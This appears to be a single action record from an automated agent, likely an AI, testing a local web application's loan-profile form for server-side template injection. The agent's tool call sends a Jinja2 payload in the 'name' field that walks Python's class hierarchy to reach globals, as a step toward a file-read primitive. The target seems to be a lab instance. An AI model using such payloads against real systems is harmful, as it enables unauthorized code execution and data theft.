# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 验证不依赖文件读取的纯属性访问payload是否在true分支触发500，以区分是if条件解析问题还是文件操作问题

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 500表示属性访问在if内可触发异常，302表示if块本身被静默处理","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ","method":"POST","post-params":"name={% if 1==1 %}{{''.__class__.__mro__[1].__subclasses__()[0].__init__.__globals__}}{% endif %}\u0026lastname=Doe\u0026email=john@example.com\u0026loan_amount=10000.0\u0026loan_term_months=60\u0026monthly_payment=212.47","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32789/profile"},"human_readable_thought":"验证不依赖文件读取的纯属性访问payload是否在true分支触发500，以区分是if条件解析问题还是文件操作问题","identifier":"test_safe_500_true_branch","next_movements":[{"id":"rebuild_safe_read_primitive","op":"doing"}]}
```

